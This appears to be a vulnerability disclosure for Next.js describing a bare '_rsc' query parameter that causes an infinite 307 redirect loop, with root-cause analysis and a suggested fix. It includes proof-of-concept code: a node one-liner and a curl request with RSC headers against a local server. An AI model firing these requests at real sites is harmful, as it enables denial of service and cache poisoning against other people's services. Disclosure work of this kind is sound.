# Candidate Issue: RSC _rsc bare param causes redirect loop (DoS)

## Summary
When experimental.validateRSCRequestHeaders is enabled, a request with a bare
_rsc query param (no value) plus RSC headers can trigger an infinite 307
redirect loop. The client-side helper intended to replace the cache-busting
param only removes entries of the form "_rsc=...", leaving a bare "_rsc"
untouched. The server then reads the first _rsc value (empty string) and keeps
redirecting.

## Affected areas
- packages/next/src/client/components/router-reducer/set-cache-busting-search-param.ts
- packages/next/src/server/base-server.ts

## Preconditions
- experimental.validateRSCRequestHeaders = true
- isRSCRequest = true (RSC headers present)

## Impact
- Infinite 307 loop (DoS amplification per request)
- Possible CDN cache poisoning with 307 responses for RSC URLs

## Root cause
setCacheBustingSearchParamWithHash() filters only pairs starting with "_rsc="
but does not remove a bare "_rsc". URLSearchParams.get('_rsc') returns the
first occurrence (empty string), so expectedHash never matches actualHash.

## PoC (logic-only, no server)
Run in repo root:

```
node -e "function djb2Hash(str){let hash=5381;for(let i=0;i<str.length;i++){const c=str.charCodeAt(i);hash=((hash<<5)+hash+c)&0xffffffff;}return hash>>>0;}function hexHash(str){return djb2Hash(str).toString(36).slice(0,5);}function compute(prefetch,seg,state,next){if((prefetch===undefined||prefetch==='0')&&seg===undefined&&state===undefined&&next===undefined)return '';return hexHash([prefetch||'0',seg||'0',state||'0',next||'0'].join(','));}const expected=compute('1','/_full','STATE','/app');const url=new URL('http://localhost/app?_rsc');const raw=url.search.startsWith('?')?url.search.slice(1):url.search;const pairs=raw.split('&').filter(p=>p && !p.startsWith('_rsc='));pairs.push(`_rsc=${expected}`);url.search=pairs.length?`?${pairs.join('&')}`:'';const actual=new URL(url.toString()).searchParams.get('_rsc');console.log({expected,url:url.toString(),actual,match:expected===actual});"
```

Expected output: match: false, url includes "?_rsc&_rsc=<hash>".

## PoC (full runtime)
1) Enable in next.config.js:

```
module.exports = { experimental: { validateRSCRequestHeaders: true } }
```

2) Run a Next app that serves an app router page.
3) Send a request with a bare _rsc param plus RSC headers:

```
curl -I "http://localhost:3000/app?_rsc" \
  -H "RSC: 1" \
  -H "Next-Router-Prefetch: 1" \
  -H "Next-Router-Segment-Prefetch: /_full" \
  -H "Next-Router-State-Tree: any-nonempty-value"
```

4) Observe 307 Location: /app?_rsc&_rsc=<hash>.
5) Repeat the request to the new Location; it redirects again, forming a loop.

## Why this appears unintended
- The comment in setCacheBustingSearchParamWithHash says it "always remove[s]
  any existing cache busting param", but it misses the bare "_rsc" case.
- Test coverage only checks "_rsc=" style params, not bare "_rsc".

## Suggested fix
- In setCacheBustingSearchParamWithHash, drop any pair whose key is "_rsc"
  (including bare "_rsc" with no value). Example:
  pair.split('=')[0] !== NEXT_RSC_UNION_QUERY
- Optionally, in base-server, treat multiple _rsc values as invalid and
  canonicalize once.

## References
- packages/next/src/client/components/router-reducer/set-cache-busting-search-param.ts:L78-L89
- packages/next/src/server/base-server.ts:L2071-L2093
